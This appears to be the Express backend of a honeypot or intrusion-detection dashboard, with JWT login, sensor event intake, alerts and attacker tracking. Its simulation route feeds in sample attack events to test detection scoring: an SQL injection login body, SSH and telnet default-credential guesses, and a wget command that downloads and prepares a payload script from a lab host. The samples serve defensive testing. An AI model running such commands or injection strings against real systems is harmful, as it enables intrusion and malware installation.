import express from 'express';
import cors from 'cors';
import helmet from 'helmet';
import bcrypt from 'bcryptjs';
import jwt from 'jsonwebtoken';
import { config as defaultConfig } from './config.js';
import { evaluateEvent, validateEventPayload } from './scoring.js';

export function createApp({ store, io = null, mailer = null, config = defaultConfig }) {
  const app = express();
  app.use(helmet({ contentSecurityPolicy: false }));
  app.use(cors({ origin: config.clientOrigin, credentials: true }));
  app.use(express.json({ limit: '256kb' }));

  function requireJwt(req, res, next) {
    const auth = req.headers.authorization || '';
    const token = auth.startsWith('Bearer ') ? auth.slice(7) : null;
    if (!token) {
      return res.status(401).json({ error: 'Authentication token required' });
    }
    try {
      req.user = jwt.verify(token, config.jwtSecret);
      return next();
    } catch {
      return res.status(401).json({ error: 'Invalid or expired token' });
    }
  }

  function requireApiKey(req, res, next) {
    const key = req.headers['x-api-key'];
    if (!key || key !== config.sensorApiKey) {
      return res.status(401).json({ error: 'Invalid or missing sensor API key' });
    }
    return next();
  }

  app.get('/api/health', (_req, res) => {
    res.json({ status: 'ok', storeMode: store.mode });
  });

  // POST /api/auth/login
  app.post('/api/auth/login', async (req, res) => {
    const { email, password } = req.body || {};
    if (!email || !password) {
      return res.status(400).json({ error: 'Email and password are required' });
    }
    const user = await store.findUserByEmail(email);
    if (!user || !bcrypt.compareSync(password, user.passwordHash)) {
      return res.status(401).json({ error: 'Invalid email or password' });
    }
    const token = jwt.sign(
      { sub: String(user._id), email: user.email, name: user.name, role: user.role },
      config.jwtSecret,
      { expiresIn: '12h' }
    );
    return res.json({
      token,
      user: { id: String(user._id), name: user.name, email: user.email, role: user.role },
    });
  });

  // POST /api/auth/register
  app.post('/api/auth/register', async (req, res) => {
    const { name, email, password } = req.body || {};
    if (!name || !email || !password || password.length < 6) {
      return res.status(400).json({ error: 'Name, email, and password (min 6 chars) are required' });
    }
    const existing = await store.findUserByEmail(email);
    if (existing) {
      return res.status(409).json({ error: 'Account already exists for this email' });
    }
    const passwordHash = bcrypt.hashSync(password, 10);
    const user = await store.createUser({ name, email, passwordHash, role: 'analyst' });
    const token = jwt.sign(
      { sub: String(user._id), email: user.email, name: user.name, role: user.role },
      config.jwtSecret,
      { expiresIn: '12h' }
    );
    return res.status(201).json({
      token,
      user: { id: String(user._id), name: user.name, email: user.email, role: user.role },
    });
  });

  app.get('/api/auth/me', requireJwt, (req, res) => {
    res.json({ user: { id: req.user.sub, name: req.user.name, email: req.user.email, role: req.user.role } });
  });

  // POST /api/events (API key auth from Detection Engine)
  app.post('/api/events', requireApiKey, async (req, res) => {
    const errors = validateEventPayload(req.body);
    if (errors.length > 0) {
      return res.status(400).json({ error: 'Malformed event payload', details: errors });
    }

    const result = await store.insertEvent(req.body, config.alertThreshold);
    if (io) {
      io.emit('event:new', result.event);
      if (result.alert) {
        io.emit('alert:new', result.alert);
      }
    }
    if (result.shouldSendEmail && result.alert && mailer) {
      await mailer.sendAlertEmail(result.alert);
    }

    return res.status(201).json({ event: result.event, alert: result.alert });
  });

  // GET /api/events (JWT auth)
  app.get('/api/events', requireJwt, async (req, res) => {
    const { ip, service, severity, from, to, search, limit } = req.query;
    const events = await store.listEvents({ ip, service, severity, from, to, search, limit });
    res.json({ events });
  });

  // GET /api/stats (JWT auth)
  app.get('/api/stats', requireJwt, async (_req, res) => {
    const stats = await store.getStats();
    res.json(stats);
  });

  // GET /api/alerts (JWT auth)
  app.get('/api/alerts', requireJwt, async (_req, res) => {
    const alerts = await store.listAlerts();
    res.json({ alerts });
  });

  // PATCH /api/alerts/:id (JWT auth)
  app.patch('/api/alerts/:id', requireJwt, async (req, res) => {
    const updated = await store.acknowledgeAlert(req.params.id, req.user.email);
    if (!updated) {
      return res.status(404).json({ error: 'Alert not found' });
    }
    if (io) {
      io.emit('alert:updated', updated);
    }
    return res.json({ alert: updated });
  });

  // GET /api/attackers (JWT auth)
  app.get('/api/attackers', requireJwt, async (_req, res) => {
    const attackers = await store.listAttackers();
    res.json({ attackers });
  });

  // POST /api/simulate (JWT auth - lab scenario runner matching Table VII of the paper)
  app.post('/api/simulate', requireJwt, async (req, res) => {
    const { scenario } = req.body || {};
    const templates = {
      benign_http: {
        srcIp: '192.168.56.105',
        srcPort: 54120,
        dstPort: 80,
        service: 'http',
        http: { method: 'GET', path: '/', headers: { 'user-agent': 'Mozilla/5.0' }, body: '' },
        _freqCount: 1,
      },
      sqli_http: {
        srcIp: '192.168.56.108',
        srcPort: 54210,
        dstPort: 80,
        service: 'http',
        http: { method: 'POST', path: '/admin/login', headers: { 'user-agent': 'curl/8.5.0' }, body: "username=admin' OR 1=1--" },
        _freqCount: 4,
      },
      nmap_scan: {
        srcIp: '192.168.56.112',
        srcPort: 48200,
        dstPort: 22,
        service: 'ssh',
        _distinctPortsCount: 12,
        _freqCount: 10,
      },
      ssh_bruteforce: {
        srcIp: '192.168.56.20',
        srcPort: 51900,
        dstPort: 22,
        service: 'ssh',
        credentials: Array.from({ length: 8 }, (_, i) => ({ username: 'root', password: `pass${i}` })),
        _freqCount: 8,
      },
      telnet_malware: {
        srcIp: '192.168.56.35',
        srcPort: 44910,
        dstPort: 23,
        service: 'telnet',
        credentials: [{ username: 'root', password: 'toor' }],
        commands: ['wget http://192.168.56.99/payload.sh && chmod +x payload.sh'],
        _freqCount: 9,
      },
    };

    const template = templates[scenario];
    if (!template) {
      return res.status(400).json({ error: 'Unknown scenario' });
    }

    const priorSessionCount = await store.getAttackerSessionCount(template.srcIp);
    const recentIpEvents = await store.getRecentEventsForIp(template.srcIp);
    const scored = evaluateEvent(template, { recentIpEvents, priorSessionCount, threshold: config.alertThreshold });
    delete scored._freqCount;
    delete scored._distinctPortsCount;

    const result = await store.insertEvent(scored, config.alertThreshold);
    if (io) {
      io.emit('event:new', result.event);
      if (result.alert) io.emit('alert:new', result.alert);
    }
    return res.status(201).json({ event: result.event, alert: result.alert });
  });

  return app;
}
